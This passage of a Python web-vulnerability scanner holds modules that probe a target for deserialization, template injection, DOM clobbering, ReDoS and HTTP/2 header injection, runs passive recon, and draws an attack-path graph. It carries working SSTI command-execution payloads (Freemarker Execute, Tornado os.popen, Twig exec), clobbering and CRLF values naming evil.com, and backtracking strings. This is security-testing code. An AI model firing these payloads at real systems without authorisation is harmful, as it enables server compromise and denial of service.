
    if not found:
        good("GraphQL Deep: No critical GraphQL vulnerabilities found")
    _module_done("graphql_deep")


# ═══ MODULE 139 — DESERIALIZATION DETECTION (v15.0) ═══════════════
def deserialization_scan(url):
    """MODULE 139 — Java/PHP/Python deserialization gadget detection."""
    if _module_skip("deserial_deep"):
        info("Skipping Deserialization Deep (already done)"); return
    section("MODULE 139 — DESERIALIZATION GADGET DETECTION","⚙")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False

    # Magic bytes for serialized objects
    java_magic   = b"\xac\xed\x00\x05"       # Java serialization magic
    php_serial   = b'O:8:"stdClass"'          # PHP serialized object
    python_pickle = b"\x80\x04\x95"           # Python pickle protocol 4
    ruby_marshal  = b"\x04\x08"               # Ruby Marshal

    # Detection via error messages
    deser_error_signs = [
        "java.io.","objectinputstream","classnotfound","deserializ",
        "unserialize","pickle","marshal.loads","readobject",
        "gadget chain","ysoserial","commons-collections",
        "InvalidClassException","ClassCastException",
        "StreamCorruptedException","NotSerializableException",
    ]

    # Payloads that trigger errors (safe — no actual RCE)
    test_payloads = [
        # Truncated Java payload (causes StreamCorruptedException)
        ("java",   b"\xac\xed\x00\x05sr\x00\x0bTest",
         "application/octet-stream"),
        # PHP unserialize with bad class
        ("php",    b'O:7:"TESTING":0:{}',
         "application/x-www-form-urlencoded"),
        # Python pickle with invalid data
        ("python", b"\x80\x04\x95TESTING",
         "application/octet-stream"),
    ]

    # Endpoints likely to accept serialized data
    deser_endpoints = [
        base+"/api/deserialize",
        base+"/api/object",
        base+"/api/data",
        base+"/rmi",
        base+"/jmx",
        base+"/api/session",
        base+"/session/restore",
        base+"/api/import",
        base+"/api/batch",
    ]

    for ep in deser_endpoints:
        for lang, payload, ct in test_payloads:
            try:
                r = SESSION.post(ep, data=payload,
                                 headers={"Content-Type":ct},
                                 timeout=TIMEOUT, verify=False)
                resp_l = r.text.lower()
                if any(s in resp_l for s in deser_error_signs):
                    add("deserial_deep", {
                        "type": f"Deserialization Endpoint ({lang.upper()})",
                        "severity": "Critical",
                        "url": ep,
                        "language": lang,
                        "detail": (
                            f"{lang.upper()} deserialization error detected at {ep}. "
                            "If using vulnerable gadget chains (CommonsCollections, Spring, etc.), "
                            "this enables Remote Code Execution."),
                        "remediation": (
                            "1. Never deserialize untrusted data\n"
                            "2. Use allowlist of safe classes (Java: look-ahead ObjectInputStream)\n"
                            "3. Update all libraries (ysoserial gadget chains in old Commons)\n"
                            "4. Use data formats instead of serialization (JSON, Protobuf)\n"
                            "5. Implement RASP to block deserialization gadget execution"),
                    })
                    vuln(f"{lang.upper()} Deserialization endpoint at {ep}", "Critical")
                    found = True
                    break
            except Exception:
                pass

    # Also check response headers/cookies for serialization signs
    try:
        r = SESSION.get(url, timeout=TIMEOUT, verify=False)
        # Check cookies for base64-encoded serialized objects
        for name, val in SESSION.cookies.items():
            try:
                import base64 as _b64
                decoded = _b64.b64decode(val + "==")
                if decoded[:4] == java_magic:
                    add("deserial_deep", {
                        "type": "Java Serialized Object in Cookie",
                        "severity": "Critical",
                        "url": url,
                        "cookie": name,
                        "detail": f"Cookie '{name}' contains Java serialized object (magic bytes AC ED 00 05). Full RCE via ysoserial gadget chains.",
                        "remediation": "Replace Java serialization cookies with signed JSON/JWT tokens. Never deserialize cookie values.",
                    })
                    vuln(f"Java Serialized Object in cookie '{name}'", "Critical")
                    found = True
                elif decoded[:2] == ruby_marshal:
                    add("deserial_deep", {
                        "type": "Ruby Marshal Object in Cookie",
                        "severity": "Critical",
                        "url": url,
                        "cookie": name,
                        "detail": f"Cookie '{name}' contains Ruby Marshal object — RCE possible",
                        "remediation": "Never use Marshal.load on cookies. Use signed JSON instead.",
                    })
                    vuln(f"Ruby Marshal Object in cookie '{name}'", "Critical")
                    found = True
            except Exception:
                pass
    except Exception:
        pass

    if not found:
        good("Deserialization: No deserialization vulnerabilities detected")
    _module_done("deserial_deep")


# ═══ MODULE 140 — ADVANCED TEMPLATE INJECTION (v15.0) ═════════════
def advanced_ssti_scan(url):
    """MODULE 140 — SSTI: Jinja2, Twig, Freemarker, Smarty, Pebble specific payloads."""
    if _module_skip("ssti_adv"):
        info("Skipping Advanced SSTI (already done)"); return
    section("MODULE 140 — ADVANCED TEMPLATE INJECTION","🧮")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False

    # Engine-specific detection payloads
    engine_payloads = [
        # (engine, detection_payload, expected_output, rce_payload)
        ("Jinja2",     "{{7*7}}",             "49",
         "{{config.items()}}"),
        ("Jinja2",     "{{7*'7'}}",           "7777777",
         "{{''.__class__.__mro__[1].__subclasses__()}}"),
        ("Twig",       "{{7*7}}",             "49",
         "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}"),
        ("Freemarker", "${7*7}",              "49",
         '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}'),
        ("Smarty",     "{$smarty.version}",   "Smarty",
         "{php}echo `id`;{/php}"),
        ("Pebble",     "{{7*7}}",             "49",
         '{%for i in 1..1%}{{i.class.forName("java.lang.Runtime")}}'),
        ("Velocity",   "#set($x=7*7)$x",     "49",
         '#set($e="e")#set($a=$e.getClass().forName("java.lang.Runtime").getMethod("exec","".class))'),
        ("Mako",       "${7*7}",              "49",
         '${7*7}'),
        ("ERB",        "<%= 7*7 %>",          "49",
         '<%= `id` %>'),
        ("Tornado",    "{{ 7*7 }}",           "49",
         "{% import os %}{{ os.popen('id').read() }}"),
    ]

    test_params = list(params.keys())[:3] if params else ["name","search","q","msg","template","text","input"]

    for pname in test_params:
        for engine, detect_payload, expected, rce_payload in engine_payloads:
            ep = f"{base}{parsed.path}?{pname}={_ue(detect_payload)}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                resp_text = r.text
                # Check if math was evaluated
                if expected in resp_text:
                    sev = "Critical"
                    add("ssti_adv", {
                        "type": f"SSTI — {engine} Template Injection",
                        "severity": sev,
                        "url": ep,
                        "engine": engine,
                        "param": pname,
                        "payload": detect_payload,
                        "expected": expected,
                        "rce_payload": rce_payload,
                        "detail": (
                            f"{engine} template injection confirmed: '{detect_payload}' → '{expected}'. "
                            f"RCE payload for testing: {rce_payload[:80]}. "
                            "Full server compromise possible."),
                        "remediation": (
                            "1. Never render user input as a template\n"
                            f"2. Use {engine} sandboxed environment\n"
                            "3. Validate and escape all template inputs\n"
                            "4. Use logic-less templates (Mustache, Handlebars)\n"
                            "5. Run template engine in a container with no shell access"),
                    })
                    vuln(f"{engine} SSTI: '{detect_payload}'→'{expected}' on param '{pname}'", sev)
                    found = True
            except Exception:
                pass
        if found: break

    if not found:
        good("Advanced SSTI: No template injection found")
    _module_done("ssti_adv")


# ═══ MODULE 141 — DOM CLOBBERING (v15.0) ══════════════════════════
def dom_clobbering_scan(url):
    """MODULE 141 — DOM Clobbering vulnerability detection."""
    if _module_skip("dom_clobber"):
        info("Skipping DOM Clobbering (already done)"); return
    section("MODULE 141 — DOM CLOBBERING","🧱")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False

    # DOM Clobbering payloads — HTML injected as content that clobbers JS globals
    clobber_payloads = [
        '<form id="config"><input id="debug" value="true"></form>',
        '<a id="config" href="javascript:alert(1)">x</a>',
        '<img id="GLOBALS" src=x>',
        '<form id="x"><input id="length" value="999"></form>',
        '<form name="document"><input name="cookie" value="clobbered"></form>',
        '<a id="baseElement" href="https://evil.com/">x</a>',
    ]

    # Look for HTML reflection points
    reflect_params = list(parse_qs(parsed.query).keys()) if parsed.query else ["q","search","content","msg","name"]

    for pname in reflect_params[:3]:
        for payload in clobber_payloads[:3]:
            ep = f"{base}{parsed.path}?{pname}={_ue(payload)}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                # Check if HTML was reflected unescaped
                if payload[:20].lower().replace("&lt;","<") in r.text.lower():
                    add("dom_clobber", {
                        "type": "DOM Clobbering",
                        "severity": "Medium",
                        "url": ep,
                        "param": pname,
                        "payload": payload,
                        "detail": (
                            f"HTML injected via param '{pname}' — DOM Clobbering possible. "
                            "Attacker can overwrite JS globals, prototype properties, "
                            "or configuration objects by injecting named HTML elements."),
                        "remediation": (
                            "1. Sanitize HTML with DOMPurify (use SANITIZE_DOM option)\n"
                            "2. Avoid using document.getElementById for config/security values\n"
                            "3. Use explicit variable declarations, not implicit window properties\n"
                            "4. Apply Content-Security-Policy to restrict inline scripts"),
                    })
                    vuln(f"DOM Clobbering via param '{pname}'", "Medium")
                    found = True
                    break
            except Exception:
                pass

    # Also check if page uses vulnerable patterns
    try:
        r = SESSION.get(url, timeout=TIMEOUT, verify=False)
        vulnerable_patterns = [
            "document.getElementById(",
            "window.config",
            "document.forms[",
            "document.links[",
            "document.anchors[",
        ]
        resp_l = r.text.lower()
        dom_patterns = [p for p in vulnerable_patterns if p.lower() in resp_l]
        if dom_patterns:
            add("dom_clobber", {
                "type": "Potential DOM Clobbering Attack Surface",
                "severity": "Low",
                "url": url,
                "patterns": dom_patterns[:3],
                "detail": f"Page uses DOM patterns vulnerable to clobbering: {dom_patterns[:3]}. Manual testing recommended.",
                "remediation": "Avoid using document.getElementById for security-sensitive values without fallback type checks.",
            })
            found = True
    except Exception:
        pass

    if not found:
        good("DOM Clobbering: No DOM clobbering attack surface found")
    _module_done("dom_clobber")


# ═══ MODULE 142 — REDOS / EVIL REGEX (v15.0) ══════════════════════
def redos_scan(url):
    """MODULE 142 — ReDoS (Regular Expression Denial of Service) detection."""
    if _module_skip("redos"):
        info("Skipping ReDoS (already done)"); return
    section("MODULE 142 — REDOS — REGEX DENIAL OF SERVICE","🐢")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False

    # ReDoS payloads — designed to trigger catastrophic backtracking
    redos_payloads = [
        "a" * 30 + "!",                    # (a+)+ type backtracking
        "a" * 25 + "b" * 25 + "!",         # (a|aa)+ type
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaX", # Simple catastrophic
        "a@" + "a" * 20 + ".com" + "!",   # Email regex
        "1" * 20 + ".",                     # Number regex
        "'" + "or " * 20 + "1=1",          # SQL-like in string
        "a" * 40,                           # Simple repeat
        "(" * 15 + "a" * 10 + ")" * 15,   # Nested groups
        "^" * 5 + "a" * 20,               # Anchored
    ]

    # Test: send payload and measure response time vs baseline
    test_params = list(params.keys())[:3] if params else ["email","username","search","query","input","pattern","regex","filter"]

    try:
        # Baseline timing
        t0 = time.time()
        SESSION.get(url, timeout=TIMEOUT, verify=False)
        baseline = time.time() - t0
    except Exception:
        baseline = 1.0

    for pname in test_params:
        for payload in redos_payloads:
            ep = f"{base}{parsed.path}?{pname}={_ue(payload)}"
            try:
                t0 = time.time()
                r = SESSION.get(ep, timeout=15, verify=False)
                elapsed = time.time() - t0
                # If response takes significantly longer than baseline — potential ReDoS
                if elapsed > baseline * 3 and elapsed > 2.0:
                    add("redos", {
                        "type": "ReDoS — Regex Denial of Service",
                        "severity": "High",
                        "url": ep,
                        "param": pname,
                        "payload": payload[:50],
                        "baseline_time": f"{baseline:.2f}s",
                        "redos_time": f"{elapsed:.2f}s",
                        "detail": (
                            f"ReDoS detected on param '{pname}': baseline {baseline:.2f}s → "
                            f"payload {elapsed:.2f}s ({elapsed/baseline:.1f}x slower). "
                            "Vulnerable regex can be used to DoS the server with a single request."),
                        "remediation": (
                            "1. Audit all regex patterns for catastrophic backtracking\n"
                            "2. Use linear-time regex engines (RE2, Oniguruma with timeout)\n"
                            "3. Set regex timeout/step limits\n"
                            "4. Use safe-regex npm package to detect vulnerable patterns\n"
                            "5. Rate-limit endpoints that do regex matching"),
                    })
                    vuln(f"ReDoS on param '{pname}' — {elapsed:.1f}s vs {baseline:.1f}s baseline", "High")
                    found = True
                    break
            except Exception:
                pass

    if not found:
        good("ReDoS: No regex denial of service detected")
    _module_done("redos")


# ═══ MODULE 143 — HTTP/2 ATTACKS (v15.0) ══════════════════════════
def http2_attack_scan(url):
    """MODULE 143 — HTTP/2: Header injection, rapid reset, downgrade."""
    if _module_skip("http2_attack"):
        info("Skipping HTTP/2 Attacks (already done)"); return
    section("MODULE 143 — HTTP/2 HEADER INJECTION & ATTACKS","🚀")
    parsed = _up(url)
    found  = False

    try:
        # Check if HTTP/2 is supported
        import httpx as _httpx
        try:
            client = _httpx.Client(http2=True, verify=False, timeout=TIMEOUT)
            r = client.get(url)
            if r.http_version == "HTTP/2":
                info(f"  HTTP/2: server supports HTTP/2")
                # Test HTTP/2 header injection via pseudo-headers
                # Injecting CRLF in HTTP/2 headers (should be blocked but test it)
                try:
                    r2 = client.get(url, headers={
                        "x-custom": "test\r\nX-Injected: evil\r\n",
                        "x-forwarded-host": "evil.com",
                    })
                    if "X-Injected" in r2.text or "evil.com" in r2.text:
                        add("http2_attack", {
                            "type": "HTTP/2 Header Injection",
                            "severity": "High",
                            "url": url,
                            "detail": "HTTP/2 server reflects injected header values — response splitting possible",
                            "remediation": "Sanitize and validate all header values on HTTP/2 endpoints.",
                        })
                        vuln("HTTP/2 Header Injection", "High")
                        found = True
                except Exception:
                    pass
                # Note HTTP/2 Rapid Reset CVE-2023-44487
                add("http2_attack", {
                    "type": "HTTP/2 Rapid Reset Potential (CVE-2023-44487)",
                    "severity": "Medium",
                    "url": url,
                    "detail": "Server uses HTTP/2 — verify it is patched against Rapid Reset DDoS (CVE-2023-44487). Unpatched servers can be overwhelmed with RST_STREAM frames.",
                    "remediation": (
                        "1. Update nginx/Apache/H2O/Go HTTP/2 libraries\n"
                        "2. Apply OS-level patches for HTTP/2 Rapid Reset\n"
                        "3. Enable rate limiting per connection\n"
                        "4. Use CDN/WAF that handles Rapid Reset mitigation"),
                })
                found = True
                good(f"HTTP/2: server confirmed — vulnerability notes added")
            else:
                info(f"  HTTP/2: server uses {r.http_version} (not HTTP/2)")
                # Check if HTTP/2 downgrade possible
                add("http2_attack", {
                    "type": "HTTP/2 Not Enabled",
                    "severity": "Info",
                    "url": url,
                    "detail": f"Server uses {r.http_version}. Consider enabling HTTP/2 for performance and security (ALPN negotiation).",
                    "remediation": "Enable HTTP/2 in nginx/Apache. HTTP/2 prevents some HTTP/1.1-specific attacks.",
                })
            client.close()
        except Exception as _he:
            info(f"  HTTP/2: httpx test failed ({_he}) — checking via curl")
            # Fallback: check via response headers
            r = SESSION.get(url, timeout=TIMEOUT, verify=False)
            alt_svc = r.headers.get("alt-svc","")
            if "h2" in alt_svc or "h3" in alt_svc:
                info(f"  HTTP/2: Alt-Svc header indicates h2/h3 support: {alt_svc}")
    except ImportError:
        # httpx not available, check via headers
        try:
            r = SESSION.get(url, timeout=TIMEOUT, verify=False)
            alt_svc = r.headers.get("alt-svc","")
            if "h2" in alt_svc:
                add("http2_attack", {
                    "type": "HTTP/2 Supported (httpx needed for deep test)",
                    "severity": "Info",
                    "url": url,
                    "detail": f"Server advertises HTTP/2 via Alt-Svc: {alt_svc}. Install httpx for deeper HTTP/2 testing.",
                    "remediation": "pip install httpx[http2]",
                })
                found = True
        except Exception:
            pass
    except Exception as _e:
        warn(f"HTTP/2 scan error: {_e}")

    if not found:
        good("HTTP/2: No critical HTTP/2 vulnerabilities found")
    _module_done("http2_attack")


# ═══ MODULE 144 — PASSIVE RECON MODE (v15.0) ══════════════════════
def passive_recon_scan(url):
    """MODULE 144 — Passive reconnaissance (no active scanning of target)."""
    if _module_skip("passive_recon"):
        info("Skipping Passive Recon (already done)"); return
    section("MODULE 144 — PASSIVE RECONNAISSANCE (No Active Scan)","🔭")
    parsed = _up(url)
    host   = parsed.netloc.split(":")[0]
    parts  = host.split(".")
    domain = ".".join(parts[-2:]) if len(parts)>1 else host
    found  = False

    # 1. Shodan-style: Check URLScan.io for past scans
    try:
        r = SESSION.get(f"https://urlscan.io/api/v1/search/?q=domain:{domain}&size=5",
                       timeout=10, verify=False)
        if r.status_code == 200:
            data = json.loads(r.text)
            results = data.get("results",[])
            if results:
                screenshots = [r_.get("screenshot","") for r_ in results[:3]]
                tech = []
                for r_ in results:
                    page = r_.get("page",{})
                    tech.extend(page.get("domain","").split())
                info(f"  Passive: URLScan found {len(results)} past scans of {domain}")
                add("passive_recon", {
                    "type": "URLScan.io Intelligence",
                    "severity": "Info",
                    "url": f"https://urlscan.io/search/#domain:{domain}",
                    "domain": domain,
                    "past_scans": len(results),
                    "detail": f"URLScan.io has {len(results)} historical scans of {domain} — screenshots and technology stack available",
                    "remediation": "Review URLScan.io data to understand what attackers can learn passively.",
                })
                found = True
    except Exception:
        pass

    # 2. HackerTarget.com passive DNS
    try:
        r = SESSION.get(f"https://api.hackertarget.com/hostsearch/?q={domain}",
                       timeout=10, verify=False)
        if r.status_code == 200 and r.text and "error" not in r.text.lower()[:20]:
            hosts = [l.split(",")[0] for l in r.text.strip().split("\n") if "," in l]
            if hosts:
                info(f"  Passive: HackerTarget found {len(hosts)} hosts for {domain}")
                add("passive_recon", {
                    "type": "Passive DNS Intelligence",
                    "severity": "Info",
                    "url": f"https://api.hackertarget.com/hostsearch/?q={domain}",
                    "domain": domain,
                    "hosts_found": len(hosts),
                    "sample": hosts[:10],
                    "detail": f"Passive DNS reveals {len(hosts)} hosts for {domain}: {hosts[:5]}",
                    "remediation": "No action needed — this is public DNS data. Secure any exposed hosts.",
                })
                found = True
    except Exception:
        pass

    # 3. Web Archive / Wayback Machine — find old URLs
    try:
        wb_url = f"https://web.archive.org/cdx/search/cdx?url=*.{domain}&output=json&limit=50&fl=original&collapse=urlkey"
        r = SESSION.get(wb_url, timeout=10, verify=False)
        if r.status_code == 200:
            try:
                data = json.loads(r.text)
                urls = [row[0] for row in data[1:] if row]  # Skip header row
                # Find interesting historical URLs
                interesting = [u for u in urls if any(
                    kw in u for kw in ["/admin","/backup","/api","/config",
                                       ".sql",".bak",".zip","/debug","/test"])]
                if urls:
                    info(f"  Passive: Wayback Machine has {len(urls)} URLs for {domain}")
                    add("passive_recon", {
                        "type": "Wayback Machine Intelligence",
                        "severity": "Info" if not interesting else "Medium",
                        "url": f"https://web.archive.org/web/*/{domain}",
                        "domain": domain,
                        "total_urls": len(urls),
                        "interesting": interesting[:10],
                        "detail": f"Wayback Machine has {len(urls)} archived URLs. Interesting: {interesting[:3]}",
                        "remediation": "Test interesting historical URLs — decommissioned admin/backup pages may still work.",
                    })
                    if interesting:
                        vuln(f"Wayback Machine: {len(interesting)} interesting historical URLs", "Medium")
                    found = True
            except Exception:
                pass
    except Exception:
        pass

    # 4. SecurityHeaders.io score (passive)
    try:
        r = SESSION.get(f"https://securityheaders.com/?q={url}&followRedirects=on&hide=on",
                       timeout=10, verify=False)
        if r.status_code == 200:
            # Extract grade from response
            grade_match = re.search(r'class="[^"]*grade[^"]*"[^>]*>([A-F][+-]?)</span>', r.text)
            if grade_match:
                grade = grade_match.group(1)
                info(f"  Passive: SecurityHeaders.com grade: {grade}")
                sev = "High" if grade in ("D","F") else "Medium" if grade in ("C","B-") else "Low"
                add("passive_recon", {
                    "type": f"Security Headers Grade: {grade}",
                    "severity": sev,
                    "url": f"https://securityheaders.com/?q={url}",
                    "grade": grade,
                    "detail": f"SecurityHeaders.com gives {url} a grade of '{grade}'",
                    "remediation": "See SecurityHeaders.com report for missing security headers.",
                })
                if grade in ("D","F"):
                    vuln(f"SecurityHeaders.com grade: {grade}", sev)
                found = True
    except Exception:
        pass

    if not found:
        good("Passive Recon: Completed (passive APIs queried)")
    _module_done("passive_recon")


# ═══ ATTACK PATH GRAPH (v15.0) ════════════════════════════════════
def _build_attack_path_graph(target, out_path):
    """Build AI-style attack path visualization showing vuln chains."""
    ts_str = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    # Build attack path edges (which vulns enable which)
    attack_chains = {
        "xss":           {"leads_to": ["session_hijack","account_takeover","phishing"],
                          "requires": [], "color": "#e74c3c"},
        "sqli":          {"leads_to": ["data_exfil","auth_bypass","rce"],
                          "requires": [], "color": "#c0392b"},
        "ssrf":          {"leads_to": ["aws_imds","internal_scan","rce"],
                          "requires": [], "color": "#e67e22"},
        "aws_imds":      {"leads_to": ["cloud_takeover","s3_access"],
                          "requires": ["ssrf"], "color": "#d35400"},
        "cloud_storage": {"leads_to": ["data_exfil","credential_leak"],
                          "requires": [], "color": "#e74c3c"},
        "git_svn_deep":  {"leads_to": ["credential_leak","source_review","rce"],
                          "requires": [], "color": "#8e44ad"},
        "credential_leak":{"leads_to":["account_takeover","cloud_takeover"],
                           "requires": [], "color": "#c0392b"},
        "env_exposure":  {"leads_to": ["credential_leak","db_access","cloud_takeover"],
                          "requires": [], "color": "#e74c3c"},
        "jwt_confusion": {"leads_to": ["account_takeover","privilege_escalation"],
                          "requires": [], "color": "#16a085"},
        "oauth_oidc":    {"leads_to": ["account_takeover"],
                          "requires": [], "color": "#16a085"},
        "session_fix":   {"leads_to": ["account_takeover"],
                          "requires": [], "color": "#27ae60"},
        "ldap_inject":   {"leads_to": ["auth_bypass","data_exfil"],
                          "requires": [], "color": "#2980b9"},
        "deserial_deep": {"leads_to": ["rce","data_exfil"],
                          "requires": [], "color": "#c0392b"},
        "ssti_adv":      {"leads_to": ["rce","data_exfil"],
                          "requires": [], "color": "#c0392b"},
        "exposed_services":{"leads_to":["db_access","data_exfil","rce"],
                            "requires": [], "color": "#e74c3c"},
        "http_smuggling":{"leads_to": ["cache_poison","account_takeover","xss"],
                          "requires": [], "color": "#8e44ad"},
        "cache_poison":  {"leads_to": ["xss","phishing","account_takeover"],
                          "requires": ["http_smuggling"], "color": "#9b59b6"},
        "race_condition":{"leads_to": ["business_fraud","free_purchase"],
                          "requires": [], "color": "#e67e22"},
        "biz_logic_adv": {"leads_to": ["business_fraud","free_purchase"],
                          "requires": [], "color": "#e67e22"},
        "sub_takeover":  {"leads_to": ["phishing","xss","account_takeover"],
                          "requires": [], "color": "#16a085"},
        "nuclei":        {"leads_to": ["rce","data_exfil","account_takeover"],
                          "requires": [], "color": "#e74c3c"},
        "rfi":           {"leads_to": ["rce","data_exfil"],
                          "requires": [], "color": "#c0392b"},
    }

    # Map impact nodes
    impact_nodes = {
        "rce":              {"label":"Remote Code\nExecution","color":"#c0392b","risk":10},
        "account_takeover": {"label":"Account\nTakeover",    "color":"#e74c3c","risk":9},
        "cloud_takeover":   {"label":"Full Cloud\nTakeover", "color":"#c0392b","risk":10},
        "data_exfil":       {"label":"Data\nExfiltration",   "color":"#e74c3c","risk":9},
        "credential_leak":  {"label":"Credential\nLeak",     "color":"#e67e22","risk":8},
        "auth_bypass":      {"label":"Auth\nBypass",         "color":"#e67e22","risk":8},
        "privilege_escalation":{"label":"Privilege\nEscalation","color":"#e67e22","risk":8},
        "phishing":         {"label":"Phishing\nAttack",     "color":"#f39c12","risk":7},
        "business_fraud":   {"label":"Business\nFraud",      "color":"#e67e22","risk":8},
        "db_access":        {"label":"Database\nAccess",     "color":"#e74c3c","risk":9},
        "s3_access":        {"label":"S3 Bucket\nAccess",    "color":"#e67e22","risk":7},
        "source_review":    {"label":"Source Code\nReview",  "color":"#f39c12","risk":6},
        "internal_scan":    {"label":"Internal\nNetwork",    "color":"#e67e22","risk":8},
        "session_hijack":   {"label":"Session\nHijack",      "color":"#e74c3c","risk":9},
        "cache_poison":     {"label":"Cache\nPoisoning",     "color":"#9b59b6","risk":7},
        "free_purchase":    {"label":"Free\nPurchase",       "color":"#e67e22","risk":7},
    }

    # Find which attack chains are relevant to this scan
    active_vulns  = {cat: data for cat, data in attack_chains.items()
                     if cat in FINDINGS and FINDINGS[cat]}

    # Build JS nodes/edges for D3-style visualization
    nodes_js = []
    edges_js = []
    all_nodes = {}
    node_id   = 0

    # Add vulnerability nodes (found ones)
    for cat, chain in active_vulns.items():
        nid = f"vuln_{cat}"
        emoji = CAT_TITLES.get(cat, ("⚠","",cat))[0]
        label = CAT_TITLES.get(cat, ("","",cat))[1] or cat
        # Count critical/high findings
        items = FINDINGS.get(cat,[])
        sevs  = [i.get("severity","") for i in items if isinstance(i,dict)]
        is_critical = "Critical" in sevs
        nodes_js.append(f"""{{id:"{nid}",label:"{emoji} {label}",
            type:"vuln",color:"{chain['color']}",
            critical:{"true" if is_critical else "false"},
            count:{len(items)}}}""")
        all_nodes[cat] = nid
        node_id += 1

    # Add impact nodes that are reachable
    reachable_impacts = set()
    for cat, chain in active_vulns.items():
        for impact in chain["leads_to"]:
            reachable_impacts.add(impact)

    for impact in reachable_impacts:
        if impact in impact_nodes:
            nid = f"impact_{impact}"
            idata = impact_nodes[impact]
            nodes_js.append(f"""{{id:"{nid}",label:"{idata['label']}",
                type:"impact",color:"{idata['color']}",risk:{idata['risk']}}}""")
            all_nodes[impact] = nid

    # Build edges
    for cat, chain in active_vulns.items():
        from_id = all_nodes.get(cat, f"vuln_{cat}")
        for impact in chain["leads_to"]:
            if impact in all_nodes:
                edges_js.append(f"""{{from:"{from_id}",to:"{all_nodes[impact]}"}}""")
        for req in chain["requires"]:
            if req in active_vulns:
                to_id = all_nodes.get(req, f"vuln_{req}")
                edges_js.append(f"""{{from:"{all_nodes.get(req,to_id)}",to:"{from_id}",dashed:true}}""")

    nodes_data = "[\n" + ",\n".join(nodes_js) + "\n]"
    edges_data = "[\n" + ",\n".join(edges_js) + "\n]"

    counts = _sev_counts()
    score  = _risk_score()

    html = f"""<!DOCTYPE html>
<html lang="en"><head>
<meta charset="UTF-8"><title>Attack Path Graph</title>
<script src="https://cdnjs.cloudflare.com/ajax/libs/vis-network/9.1.6/vis-network.min.js"></script>
<link  href="https://cdnjs.cloudflare.com/ajax/libs/vis-network/9.1.6/vis-network.min.css" rel="stylesheet">
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{font-family:'Segoe UI',sans-serif;background:#0d1117;color:#e6edf3}}
.hdr{{background:linear-gradient(135deg,#1a1a2e,#0f3460);padding:20px 30px;display:flex;justify-content:space-between;align-items:center}}
.hdr h1{{font-size:1.3em;font-weight:300;letter-spacing:1px}}
.stats{{display:flex;gap:12px}}
.stat{{text-align:center;padding:8px 14px;background:rgba(255,255,255,.1);border-radius:6px}}
.stat .n{{font-size:1.4em;font-weight:bold}}
.stat .l{{font-size:.7em;opacity:.7}}
#graph{{width:100%;height:calc(100vh - 80px);background:#0d1117}}
.legend{{position:fixed;bottom:20px;left:20px;background:rgba(13,17,23,.9);
         border:1px solid #30363d;border-radius:8px;padding:12px 16px}}
.legend h3{{font-size:.8em;margin-bottom:8px;opacity:.7}}
.leg-row{{display:flex;align-items:center;gap:8px;margin:4px 0;font-size:.8em}}
.dot{{width:12px;height:12px;border-radius:50%}}
.leg-dashed{{opacity:.6;font-style:italic}}
</style></head><body>
<div class="hdr">
  <h1>⚔ ATTACK PATH GRAPH — {target}</h1>
  <div class="stats">
    <div class="stat"><div class="n" style="color:#c0392b">{counts.get("Critical",0)}</div><div class="l">Critical</div></div>
    <div class="stat"><div class="n" style="color:#e67e22">{counts.get("High",0)}</div><div class="l">High</div></div>
    <div class="stat"><div class="n" style="color:#f1c40f">{counts.get("Medium",0)}</div><div class="l">Medium</div></div>
    <div class="stat"><div class="n">{score:.0f}</div><div class="l">Risk Score</div></div>
    <div class="stat"><div class="n" style="color:#e74c3c">{len(active_vulns)}</div><div class="l">Attack Paths</div></div>
  </div>
</div>
<div id="graph"></div>
<div class="legend">
  <h3>Legend</h3>
  <div class="leg-row"><div class="dot" style="background:#c0392b"></div> Vulnerability (Critical)</div>
  <div class="leg-row"><div class="dot" style="background:#e67e22"></div> Vulnerability (High)</div>
  <div class="leg-row"><div class="dot" style="background:#2c3e50;border:2px solid #95a5a6"></div> Impact Node</div>
  <div class="leg-row leg-dashed">- - → Requires (chain)</div>
  <div class="leg-row">──→ Leads to (impact)</div>
</div>
<script>
const nodes = new vis.DataSet({nodes_data});
const edges = new vis.DataSet({edges_data});
const container = document.getElementById("graph");
const options = {{
  nodes: {{
    shape: "box",
    font: {{color:"#e6edf3",size:12,face:"Segoe UI"}},
    borderWidth: 2,
    shadow: {{enabled:true,color:"rgba(0,0,0,0.5)",size:8}},
    margin: 8,
  }},
  edges: {{
    arrows: {{to:{{enabled:true,scaleFactor:0.7}}}},
    color: {{color:"#58a6ff",opacity:0.8}},
    width: 1.5,
    smooth: {{type:"curvedCW",roundness:0.2}},
  }},
  physics: {{
    enabled: true,
    solver: "forceAtlas2Based",
    forceAtlas2Based: {{gravitationalConstant:-60,springLength:150,springConstant:0.05}},
    stabilization: {{iterations:150}},
  }},
  layout: {{improvedLayout:true}},
  interaction: {{hover:true,zoomView:true,dragView:true}},
}};
// Style nodes by type
nodes.forEach(function(n){{
  if(n.type === "impact"){{
    nodes.update({{id:n.id,shape:"diamond",size:20,
      color:{{background:n.color,border:"#ffffff",highlight:{{background:n.color}}}}}});
  }} else {{
    nodes.update({{id:n.id,
      color:{{background:n.critical?"#c0392b":"#1f2937",border:n.color,
              highlight:{{background:n.color}}}},
      borderWidth: n.critical?3:2}});
  }}
}});
// Style dashed edges
edges.forEach(function(e){{
  if(e.dashed) edges.update({{id:e.id,dashes:true,color:{{color:"#8b949e"}}}});
}});
const network = new vis.Network(container, {{nodes,edges}}, options);
network.on("click", function(p){{
  if(p.nodes.length > 0){{
    const n = nodes.get(p.nodes[0]);
    alert(n.label.replace("\\n"," ") + "\\nType: " + (n.type==="impact"?"Impact Node":"Vulnerability\\nFindings: "+n.count));
  }}
}});
</script>
</body></html>"""

    with open(out_path, "w", encoding="utf-8") as f:
        f.write(html)
    good(f"Attack Path Graph saved: {out_path}")


# ═══ CREDENTIAL STUFFING SIMULATION (v15.0) ════════════════════════
def credential_stuffing_sim(url, wordlist=None):
